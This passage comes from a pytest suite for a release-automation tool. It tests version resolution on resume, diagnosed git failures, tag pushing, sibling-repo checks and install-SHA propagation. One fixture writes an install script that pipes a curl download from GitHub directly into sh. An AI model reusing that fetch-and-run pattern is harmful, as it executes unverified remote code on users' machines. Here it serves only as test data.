    (root / "go.mod").write_text("module github.com/punt-labs/test-go\n\ngo 1.25.0\n")
    (root / "main.go").write_text("package main\n\nfunc main() {}\n")
    (root / "CHANGELOG.md").write_text(
        "# Changelog\n\n## [Unreleased]\n\n### Added\n\n- New feature\n"
    )
    workflows_dir = root / ".github" / "workflows"
    workflows_dir.mkdir(parents=True)
    (workflows_dir / "release.yml").write_text("")
    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["tag", tag], cwd=d)
    _git(["fetch", "origin"], cwd=d)
    return root


def test_run_release_go_resume_from_tag_without_version_fails_loud(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Resuming a Go release AT the tag phase without --version must fail
    loud, not silently run the rest of the pipeline against the PREVIOUS
    release's tag.

    The new tag doesn't exist until Phase 5 itself runs, so
    `_get_project_version` (git tags, for Go) cannot tell the version this
    resumed run is meant to produce apart from the one already tagged.
    ``run_release`` converts every ``ReleaseError`` to ``SystemExit(1)`` at
    its own boundary, so the diagnosed message is asserted from stdout.
    """
    root = _make_go_project(tmp_path)

    with pytest.raises(SystemExit):
        run_release(str(root), resume_from="tag")

    assert "Cannot detect the version to resume with" in capsys.readouterr().out


def test_run_release_go_resume_before_tag_without_version_fails_loud(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """The same guard applies resuming from any phase at or before the tag
    phase, not only "tag" itself — e.g. "release-pr", one phase earlier.
    """
    root = _make_go_project(tmp_path)

    with pytest.raises(SystemExit):
        run_release(str(root), resume_from="release-pr")

    assert "Cannot detect the version to resume with" in capsys.readouterr().out


def test_run_release_go_resume_after_tag_without_version_still_works(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Resuming a Go release AFTER the tag phase without --version is
    unaffected — the new tag already exists by then, so the latest git tag
    genuinely is the version this run is resuming, not the previous one.
    """

    root = _make_go_project(tmp_path, tag="v0.2.0")

    class _StopAfterVersion(BaseException):
        """Sentinel raised once version resolution has succeeded."""

    def _stop(*_args: object, **_kwargs: object) -> None:
        raise _StopAfterVersion

    monkeypatch.setattr(release, "_phase6_ci_wait", _stop)

    with pytest.raises(_StopAfterVersion):
        run_release(str(root), resume_from="ci")


def test_run_release_non_go_resume_from_tag_without_version_unaffected(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A non-Go resume from the tag phase without --version is unaffected —
    pyproject.toml already carries the bumped version regardless of
    whether the tag exists yet, so there is no ambiguity to guard against.
    """

    root = _make_release_project(tmp_path)

    class _StopAfterVersion(BaseException):
        """Sentinel raised once version resolution has succeeded."""

    def _stop(*_args: object, **_kwargs: object) -> None:
        raise _StopAfterVersion

    monkeypatch.setattr(release, "_phase5_tag", _stop)

    with pytest.raises(_StopAfterVersion):
        run_release(str(root), resume_from="tag")


@pytest.mark.parametrize(
    ("resume_from", "stop_at", "is_recorded"),
    [
        pytest.param("release-pr", "_phase4_release_pr", True, id="past-build"),
        pytest.param("build", "_phase3_build", False, id="at-build"),
    ],
)
def test_run_release_resumed_past_build_records_the_unrun_version_check(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    skips: SkipRecorder,
    resume_from: str,
    stop_at: str,
    is_recorded: bool,
) -> None:
    """Phase 3 imports the wheel; a resume after it must say that never ran."""

    root = _make_release_project(tmp_path)

    class _StopAtPhase(BaseException):
        """Sentinel raised by the first phase the resumed run reaches."""

    def _stop(*_args: object, **_kwargs: object) -> None:
        raise _StopAtPhase

    monkeypatch.setattr(release, stop_at, _stop)

    with pytest.raises(_StopAtPhase):
        run_release(str(root), resume_from=resume_from)

    assert (RESUMED_PAST_BUILD_SKIP in skips.drain()) is is_recorded


def test_run_release_resume_plugin_only_no_version_flag(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Resuming a plugin-only release without --version must not hard-fail.

    The failure mode is "Error: No pyproject.toml found" when resuming a
    marketplace-only plugin release past phase 1.
    """

    root = _make_language_none_plugin_project(tmp_path)

    class _StopAfterVersion(BaseException):
        """Sentinel raised once version resolution has succeeded."""

    def _stop(*_args: object, **_kwargs: object) -> None:
        raise _StopAfterVersion

    monkeypatch.setattr(release, "_phase3_build", _stop)

    with pytest.raises(_StopAfterVersion):
        run_release(str(root), resume_from="build")


def test_run_release_fresh_plugin_only_no_version_flag(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Resolve a plugin-only project's version from plugin.json on a fresh release."""

    root = _make_language_none_plugin_project(tmp_path)

    class _StopAfterVersion(BaseException):
        """Sentinel raised once version resolution has succeeded."""

    def _stop(*_args: object, **_kwargs: object) -> None:
        raise _StopAfterVersion

    monkeypatch.setattr(release, "_phase2_version_bump", _stop)

    with pytest.raises(_StopAfterVersion):
        run_release(str(root))


def test_go_dry_run_no_side_effects(tmp_path: Path) -> None:
    """Dry run for a Go project completes without errors."""
    root = tmp_path / "go-proj"
    root.mkdir()
    _init_git_repo(root)

    (root / "go.mod").write_text("module github.com/punt-labs/test-go\n\ngo 1.25.0\n")
    (root / "main.go").write_text("package main\n\nfunc main() {}\n")
    (root / "CHANGELOG.md").write_text(
        "# Changelog\n\n## [Unreleased]\n\n### Added\n\n- New feature\n"
    )
    workflows_dir = root / ".github" / "workflows"
    workflows_dir.mkdir(parents=True)
    (workflows_dir / "release.yml").write_text("")

    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["tag", "v0.1.0"], cwd=d)
    _git(["fetch", "origin"], cwd=d)

    original_changelog = (root / "CHANGELOG.md").read_text()

    run_release(str(root), version="0.2.0", dry_run=True)

    assert (root / "CHANGELOG.md").read_text() == original_changelog


# --- GitWorkspace: git commands that must diagnose, not leak CalledProcessError ---


def test_git_workspace_ensure_on_main_diagnoses_checkout_failure(
    tmp_path: Path,
) -> None:
    """A failing `git checkout main` (when not already on main) must
    diagnose, not leak a raw CalledProcessError.

    `GitWorkspace.ensure_on_main` is called unconditionally from Phase 2,
    5, and 9's `run()` — a hook-firing checkout must not default to
    check=True.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)
    _git(["checkout", "-b", "feature"], cwd=str(root))

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "main"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: pathspec 'main' did not match"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git checkout main failed"):
        GitWorkspace(root, ops=ops).ensure_on_main()


def test_git_workspace_ensure_on_main_diagnoses_pull_failure(tmp_path: Path) -> None:
    """A failing `git pull --ff-only origin main` must diagnose — a network
    call, structurally identical in risk to `git fetch origin` (Phase 1,
    already diagnosed) and `GitWorkspace.push` (Phase 5, already
    diagnosed), so `ensure_on_main` diagnoses it too."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "pull", "--ff-only", "origin", "main"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="fatal: unable to access origin"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git pull --ff-only origin main failed"):
        GitWorkspace(root, ops=ops).ensure_on_main()


def test_git_workspace_checkout_or_create_diagnoses_existing_branch_failure(
    tmp_path: Path,
) -> None:
    """A failing `git checkout <branch>` for an already-existing branch must
    diagnose, not leak a raw CalledProcessError."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)
    _git(["branch", "release/v1.0.0"], cwd=str(root))

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "release/v1.0.0"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: pre-checkout hook rejected"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git checkout release/v1.0.0 failed"):
        GitWorkspace(root, ops=ops).checkout_or_create("release/v1.0.0")


def test_git_workspace_checkout_or_create_diagnoses_new_branch_failure(
    tmp_path: Path,
) -> None:
    """A failing `git checkout -b <branch>` for a genuinely new branch must
    diagnose, not leak a raw CalledProcessError."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "checkout", "-b", "release/v1.0.0"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="fatal: a branch named ... already exists"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git checkout -b release/v1.0.0 failed"):
        GitWorkspace(root, ops=ops).checkout_or_create("release/v1.0.0")


def test_git_workspace_commit_if_staged_diagnoses_commit_failure(
    tmp_path: Path,
) -> None:
    """A rejected `git commit` (pre-commit hook) must diagnose — the same
    hook-firing-mutation class as the Phase 4 swap commit and Phase 9
    restore commit, but this one backs *every* phase's own commit,
    including Phase 2's release-version-bump commit."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)
    (root / "release-marker.txt").write_text("v1.0.0\n")

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "commit", "-m", "chore: release v1.0.0"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="pre-commit hook rejected"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git commit failed"):
        GitWorkspace(root, ops=ops).commit_if_staged(
            ["release-marker.txt"], "chore: release v1.0.0"
        )


# --- Phase 3: build ---


def test_phase3_build_uv_build_failure_diagnoses_instead_of_leaking(
    tmp_path: Path,
) -> None:
    """A non-zero `uv build` must diagnose as a ReleaseError, not leak a raw
    CalledProcessError.

    `uv build` must not default to check=True: a raw failure would escape
    run_release's own exception handling and surface as a bare traceback,
    not just a lower-quality diagnosis.
    """

    root = _make_release_project(tmp_path)
    info = detect(root)

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["uv", "build"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="error: build backend failed"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="uv build failed"):
        Phase3Build(
            info, "0.1.0", dry_run=False, ops=ops, skips=SkipRecorder(ops=ops)
        ).run()


# --- Phase 5: tag ---


def test_phase5_tag_creation_failure_diagnoses(tmp_path: Path) -> None:
    """A failing `git tag {tag}` (disk full, permission, a lock held by a
     concurrent git process) must diagnose, not leak a raw
     CalledProcessError — kept in the same diagnosed convention as the push
     two lines below in the source, rather than left as the odd one out
    ."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)
    head_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "tag", "v1.0.0"],
                response=CompletedProcessSpec(
                    returncode=128, stderr="fatal: cannot lock ref"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git tag v1.0.0 failed"):
        Phase5Tag(info, "1.0.0", dry_run=False, ops=ops).run(release_sha=head_sha)

    assert _git_out(["tag", "--list", "v1.0.0"], cwd=str(root)) == ""


def test_phase5_tag_initial_push_failure_diagnoses_and_leaves_tag_unpushed(
    tmp_path: Path,
) -> None:
    """The very first `git push origin <tag>` failing must diagnose loudly.

    Isolated from the resume scenario below (which forces the same failure
    mode but goes on to test retry-on-resume): this test covers the failure
    moment itself — the tag lands locally at HEAD, the remote gets
    nothing, and the phase raises a diagnosed ReleaseError rather than a raw
    CalledProcessError. `GitWorkspace.push` must not default to check=True:
    a non-threaded phase like this one has no handler that would catch a raw
    CalledProcessError, so it would escape run_release's diagnosis path
    entirely and surface as a bare traceback.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)
    head_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    failing_ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "push", "origin", "v1.0.0"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="fatal: unable to access remote"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git push origin v1.0.0 failed"):
        Phase5Tag(info, "1.0.0", dry_run=False, ops=failing_ops).run(
            release_sha=head_sha
        )

    assert _git_out(["tag", "--list", "v1.0.0"], cwd=str(root)) == "v1.0.0"
    assert _git_out(["ls-remote", "--tags", "origin", "v1.0.0"], cwd=str(root)) == ""


def test_phase5_tag_resume_repushes_a_locally_created_but_unpushed_tag(
    tmp_path: Path,
) -> None:
    """Retry the push on resume if the tag exists only locally."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)
    head_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    failing_ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "push", "origin", "v1.0.0"],
                raises=subprocess.CalledProcessError(1, ["git", "push"]),
            )
        ]
    )
    with pytest.raises(subprocess.CalledProcessError):
        Phase5Tag(info, "1.0.0", dry_run=False, ops=failing_ops).run(
            release_sha=head_sha
        )

    # Local tag exists at HEAD; the remote never received it.
    assert _git_out(["tag", "--list", "v1.0.0"], cwd=str(root)) == "v1.0.0"
    assert _git_out(["ls-remote", "--tags", "origin", "v1.0.0"], cwd=str(root)) == ""

    # Resume with a clean ops double — the push must be retried, not skipped.
    resumed_ops = _fault_ops()
    Phase5Tag(info, "1.0.0", dry_run=False, ops=resumed_ops).run(release_sha=head_sha)

    assert "v1.0.0" in _git_out(
        ["ls-remote", "--tags", "origin", "v1.0.0"], cwd=str(root)
    )


def test_phase5_tag_resume_noops_when_tag_already_reached_remote(
    tmp_path: Path,
) -> None:
    """Resuming after a fully successful tag+push must not push again."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)
    head_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    Phase5Tag(info, "1.0.0", dry_run=False, ops=_fault_ops()).run(release_sha=head_sha)
    assert "v1.0.0" in _git_out(
        ["ls-remote", "--tags", "origin", "v1.0.0"], cwd=str(root)
    )

    push_calls: list[list[str]] = []

    spying_run = _recording_run(push_calls, ["git", "push"])

    Phase5Tag(
        info,
        "1.0.0",
        dry_run=False,
        ops=_fault_ops(real_run=spying_run),
    ).run(release_sha=head_sha)

    assert push_calls == [], "tag genuinely on the remote must not be re-pushed"


def test_phase5_tag_resume_fails_loud_when_remote_tag_is_a_stale_different_sha(
    tmp_path: Path,
) -> None:
    """Reject an existing remote tag that points at the wrong commit.

    A corrected local tag does not overwrite the same name on the remote.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    # Remote gets v1.0.0 at the original commit — the "stale earlier
    # attempt" this scenario recovers from.
    _git(["tag", "v1.0.0"], cwd=str(root))
    _git(["push", "origin", "v1.0.0"], cwd=str(root))
    stale_sha = _git_out(["rev-parse", "v1.0.0"], cwd=str(root))

    # Operator recovery: delete the local tag, advance HEAD, recreate the
    # local tag at the corrected commit — without re-pushing it yet.
    _git(["tag", "-d", "v1.0.0"], cwd=str(root))
    (root / "corrected.txt").write_text("corrected\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "corrected release commit"], cwd=str(root))
    _git(["tag", "v1.0.0"], cwd=str(root))
    corrected_sha = _git_out(["rev-parse", "v1.0.0"], cwd=str(root))
    assert corrected_sha != stale_sha

    push_calls: list[list[str]] = []

    spying_run = _recording_run(push_calls, ["git", "push"])

    with pytest.raises(ReleaseError, match="exists on the remote but points to"):
        Phase5Tag(
            info,
            "1.0.0",
            dry_run=False,
            ops=_fault_ops(real_run=spying_run),
        ).run(release_sha=corrected_sha)

    assert push_calls == [], "must fail loud, not silently push over the mismatch"
    # The remote still has the stale tag — the failure did not corrupt
    # anything, it only refused to proceed silently.
    assert (
        _git_out(["ls-remote", "--tags", "origin", "v1.0.0"], cwd=str(root)).split()[0]
        == stale_sha
    )


def test_phase5_tag_resume_diagnoses_ls_remote_failure(tmp_path: Path) -> None:
    """A failing `git ls-remote --tags origin` (network) in the existing-tag
    resume path must diagnose, not leak a raw CalledProcessError — same
    network risk class as `git fetch origin` (Phase 1) and this phase's own
    tag push, both already diagnosed."""

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    # Tag already exists locally at HEAD (the resume case) — reaches the
    # ls-remote call this test targets.
    _git(["tag", "v1.0.0"], cwd=str(root))
    head_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "ls-remote", "--tags", "origin"],
                response=CompletedProcessSpec(
                    returncode=1, stderr="fatal: unable to access origin"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git ls-remote --tags origin failed"):
        Phase5Tag(info, "1.0.0", dry_run=False, ops=ops).run(release_sha=head_sha)


def test_phase5_tag_resume_noops_when_remote_tag_is_annotated_at_the_same_commit(
    tmp_path: Path,
) -> None:
    """An annotated remote tag at the right commit must not read as a mismatch.

    Phase5Tag only ever creates lightweight tags itself, but the remote's
    copy of a tag can be annotated (other tooling, a manual `git tag -a`).
    `git ls-remote --tags origin <exact-tag>` (an explicit ref argument)
    never emits the peeled `^{}` line at all, and for an annotated tag its
    one line reports the tag OBJECT's own SHA — not the commit it points
    at — so comparing that directly against a local lightweight tag's
    commit SHA would treat every annotated remote tag as a mismatch, even
    one at the exact right commit.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    # Remote gets an ANNOTATED v1.0.0 at the current commit.
    _git(["tag", "-a", "v1.0.0", "-m", "annotated by other tooling"], cwd=str(root))
    _git(["push", "origin", "v1.0.0"], cwd=str(root))
    # Phase5Tag's own local tag is always lightweight, at the same commit —
    # simulate its creation directly (Phase5Tag.run only pushes here since
    # `existing` will be truthy).
    _git(["tag", "-d", "v1.0.0"], cwd=str(root))
    _git(["tag", "v1.0.0"], cwd=str(root))
    head_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    push_calls: list[list[str]] = []

    spying_run = _recording_run(push_calls, ["git", "push"])

    Phase5Tag(
        info,
        "1.0.0",
        dry_run=False,
        ops=_fault_ops(real_run=spying_run),
    ).run(release_sha=head_sha)

    assert push_calls == [], "an annotated tag at the right commit must be a no-op"


def test_phase5_tag_resume_fails_loud_when_remote_tag_is_annotated_at_a_diff_commit(
    tmp_path: Path,
) -> None:
    """An annotated remote tag at the WRONG commit must still fail loud.

    Companion to the same-commit no-op test above — proves the peeled-SHA
    resolution is being compared, not merely tolerated as "present."
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    # Remote gets an ANNOTATED v1.0.0 at the original commit.
    _git(["tag", "-a", "v1.0.0", "-m", "annotated by other tooling"], cwd=str(root))
    _git(["push", "origin", "v1.0.0"], cwd=str(root))

    # Operator recovery, as in the lightweight-mismatch test above.
    _git(["tag", "-d", "v1.0.0"], cwd=str(root))
    (root / "corrected.txt").write_text("corrected\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "corrected release commit"], cwd=str(root))
    _git(["tag", "v1.0.0"], cwd=str(root))
    corrected_sha = _git_out(["rev-parse", "v1.0.0"], cwd=str(root))

    with pytest.raises(ReleaseError, match="exists on the remote but points to"):
        Phase5Tag(
            info,
            "1.0.0",
            dry_run=False,
            ops=_fault_ops(),
        ).run(release_sha=corrected_sha)


def test_phase5_tag_tags_the_captured_release_sha_not_advanced_main_head(
    tmp_path: Path,
) -> None:
    """Phase 4c lands a further commit on main (the README install-SHA pin)
    right after the squash-merge Phase 4 itself returns — by the time
    Phase 5 runs, main HEAD is one commit ahead of the actual release.
    Passing the captured ``release_sha`` through must tag that commit, not
    whatever HEAD has since become.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    # The release squash-merge commit — this is the SHA Phase 4 would have
    # returned and threaded through to Phase 5.
    release_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    # A further commit lands on main afterward, exactly like Phase 4c's
    # README-SHA-pin commit — main HEAD is now one commit past the release.
    (root / "readme-pin.txt").write_text("pinned\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "chore: update README install SHA to v1.0.0"], cwd=str(root))
    advanced_head = _git_out(["rev-parse", "HEAD"], cwd=str(root))
    assert advanced_head != release_sha

    Phase5Tag(
        info,
        "1.0.0",
        dry_run=False,
        ops=_fault_ops(),
    ).run(release_sha=release_sha)

    assert _git_out(["rev-parse", "v1.0.0"], cwd=str(root)) == release_sha
    assert (
        _git_out(["ls-remote", "--tags", "origin", "v1.0.0"], cwd=str(root)).split()[0]
        == release_sha
    )


def test_phase5_tag_resume_fallback_finds_the_release_commit_past_an_advanced_head(
    tmp_path: Path,
) -> None:
    """``--resume-from tag`` with no captured SHA must resolve the release
    commit from git history, not tag whatever main HEAD currently is.

    Simulates the drift scenario: the release
    squash-merge commit (``chore: release vX.Y.Z``) lands, then a further
    commit (the README-SHA-pin) advances main HEAD past it, and only then
    does Phase 5 run with no ``release_sha`` in hand (a resume that skipped
    Phase 4 in this process).
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    (root / "release.txt").write_text("released\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "chore: release v1.0.0"], cwd=str(root))
    release_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    (root / "readme-pin.txt").write_text("pinned\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "chore: update README install SHA to v1.0.0"], cwd=str(root))
    advanced_head = _git_out(["rev-parse", "HEAD"], cwd=str(root))
    assert advanced_head != release_sha

    Phase5Tag(
        info,
        "1.0.0",
        dry_run=False,
        ops=_fault_ops(),
    ).run()

    assert _git_out(["rev-parse", "v1.0.0"], cwd=str(root)) == release_sha


def test_phase5_tag_resume_fallback_matches_squash_commit_with_pr_number_suffix(
    tmp_path: Path,
) -> None:
    """The fallback must match GitHub's real default squash-commit subject.

    ``gh pr merge --squash`` (no ``--subject`` override, as ``PrMerger``
    calls it) appends `` (#<pr-number>)`` to the PR title by default — the
    fallback search must match that shape, not only a bare, hand-committed
    ``chore: release vX.Y.Z`` message.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    (root / "release.txt").write_text("released\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "chore: release v1.0.0 (#429)"], cwd=str(root))
    release_sha = _git_out(["rev-parse", "HEAD"], cwd=str(root))

    (root / "readme-pin.txt").write_text("pinned\n")
    _git(["add", "."], cwd=str(root))
    _git(
        ["commit", "-m", "chore: update README install SHA to v1.0.0 (#430)"],
        cwd=str(root),
    )

    Phase5Tag(
        info,
        "1.0.0",
        dry_run=False,
        ops=_fault_ops(),
    ).run()

    assert _git_out(["rev-parse", "v1.0.0"], cwd=str(root)) == release_sha


def test_phase5_tag_resume_fallback_fails_loud_when_no_release_commit_found(
    tmp_path: Path,
) -> None:
    """No matching ``chore: release`` commit on main must raise, not
    silently fall back to tagging HEAD.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    with pytest.raises(ReleaseError, match="Could not resolve the release commit"):
        Phase5Tag(
            info,
            "1.0.0",
            dry_run=False,
            ops=_fault_ops(),
        ).run()

    assert _git_out(["tag", "--list", "v1.0.0"], cwd=str(root)) == ""


def test_phase5_tag_resume_fallback_rejects_a_manual_fix_suffix(
    tmp_path: Path,
) -> None:
    """A commit like ``chore: release v1.0.0 (manual fix)`` must NOT match —
    only a bare subject or the real GitHub squash suffix `` (#<number>)``
    does. A loose prefix check would accept any parenthesized suffix,
    including an unrelated commit that merely starts the same way.
    """

    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo_with_bare_remote(root, tmp_path / "remote.git")
    info = ProjectInfo(root=root)

    (root / "manual.txt").write_text("manual\n")
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "chore: release v1.0.0 (manual fix)"], cwd=str(root))

    with pytest.raises(ReleaseError, match="Could not resolve the release commit"):
        Phase5Tag(
            info,
            "1.0.0",
            dry_run=False,
            ops=_fault_ops(),
        ).run()

    assert _git_out(["tag", "--list", "v1.0.0"], cwd=str(root)) == ""


# --- sibling helpers ---


def test_resolve_sibling_finds_existing(tmp_path: Path) -> None:
    """Resolves a sibling repo that exists."""
    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)

    sibling = _make_sibling(tmp_path, "punt-kit", {})

    result = SiblingRepo.resolve(root, "punt-kit", ops=_fault_ops())
    assert result is not None
    assert result.path == sibling


def test_resolve_sibling_returns_none_missing(tmp_path: Path) -> None:
    """Returns None when sibling does not exist."""
    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)

    result = SiblingRepo.resolve(root, "nonexistent", ops=_fault_ops())
    assert result is None


def test_validate_sibling_names_a_detached_head(tmp_path: Path) -> None:
    sibling = _make_sibling(tmp_path, "sib", {})
    _git(["checkout", "--detach"], cwd=str(sibling))

    with pytest.raises(ReleaseError, match="Sibling sib has a detached HEAD") as caught:
        SiblingRepo(sibling, "sib", ops=_fault_ops()).validate()

    assert "on branch" not in str(caught.value)


def test_validate_sibling_fails_wrong_branch(tmp_path: Path) -> None:
    """Fails when sibling is on wrong branch."""

    sibling = _make_sibling(tmp_path, "sib", {})
    _git(["checkout", "-b", "feature"], cwd=str(sibling))

    ops = _fault_ops()
    with pytest.raises(ReleaseError, match="Sibling sib is on branch 'feature'"):
        SiblingRepo(sibling, "sib", ops=ops).validate()


def test_validate_sibling_fails_dirty(tmp_path: Path) -> None:
    """Fails when sibling has uncommitted changes."""

    sibling = _make_sibling(tmp_path, "sib", {})
    (sibling / "dirty.txt").write_text("dirty")
    _git(["add", "dirty.txt"], cwd=str(sibling))

    ops = _fault_ops()
    with pytest.raises(ReleaseError, match="Sibling sib has uncommitted changes"):
        SiblingRepo(sibling, "sib", ops=ops).validate()


def test_validate_sibling_diagnoses_branch_read_command_failure(
    tmp_path: Path,
) -> None:
    """A `git branch --show-current` command failure on a sibling checkout
    must diagnose, not leak a raw CalledProcessError.

    Sibling checkouts are far less controlled than the project's own repo
    — this call defaulted to check=True, inconsistent with
    the `git pull --ff-only` a few lines later in the same method, which
    already diagnosed its own failures.
    """

    sibling = _make_sibling(tmp_path, "sib", {})

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "branch", "--show-current"],
                response=CompletedProcessSpec(
                    returncode=128, stderr="fatal: not a git repository"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git branch --show-current failed"):
        SiblingRepo(sibling, "sib", ops=ops).validate()


def test_validate_sibling_diagnoses_status_read_command_failure(
    tmp_path: Path,
) -> None:
    """A `git status --porcelain` command failure on a sibling checkout must
    diagnose, not leak a raw CalledProcessError."""

    sibling = _make_sibling(tmp_path, "sib", {})

    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["git", "status", "--porcelain"],
                response=CompletedProcessSpec(
                    returncode=128, stderr="fatal: index file corrupt"
                ),
            )
        ]
    )

    with pytest.raises(ReleaseError, match="git status --porcelain failed"):
        SiblingRepo(sibling, "sib", ops=ops).validate()


# --- Phase 10a: install-all.sh ---


def test_propagate_install_all_updates_sha(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Updates project SHA in .github/install-all.sh."""
    root = _make_release_project(tmp_path)
    d = str(root)

    # Create tag
    _git(["tag", "v0.2.0"], cwd=d)

    # Create .github sibling with install-all.sh referencing this project
    _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                'curl -fsSL "$GH/proj/aabb001/install.sh" | sh\n'
            )
        },
    )

    # Set remote to include the project name for _get_github_repo
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    # Mock _sibling_pr_merge to avoid needing gh CLI

    calls: list[tuple[str, str, list[str]]] = []

    def mock_sibling_pr_merge(
        path: Path,
        branch: str,
        files: list[str],
        message: str,
        name: str,
        *,
        dry_run: bool,
    ) -> bool:
        calls.append((name, message, files))
        return True

    monkeypatch.setattr(release, "_sibling_pr_merge", mock_sibling_pr_merge)

    info = detect(root)
    _propagate_install_all(info, "0.2.0", dry_run=False)

    # Verify install-all.sh was updated (file content, before PR merge)
    content = (tmp_path / ".github" / "install-all.sh").read_text()
    assert "aabb001" not in content
    tag_sha = subprocess.run(
        ["git", "rev-parse", "--short", "v0.2.0"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    assert f"$GH/proj/{tag_sha}/install.sh" in content
    assert len(calls) == 1
    assert calls[0][0] == ".github"


def test_propagate_install_all_idempotent(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """No-op when SHA is already current."""
    root = _make_release_project(tmp_path)
    d = str(root)
    _git(["tag", "v0.2.0"], cwd=d)
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    # SHA already matches — install.sh's last-modifying commit is used
    install_sha = subprocess.run(
        ["git", "log", "-1", "--format=%h", "--", "install.sh"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
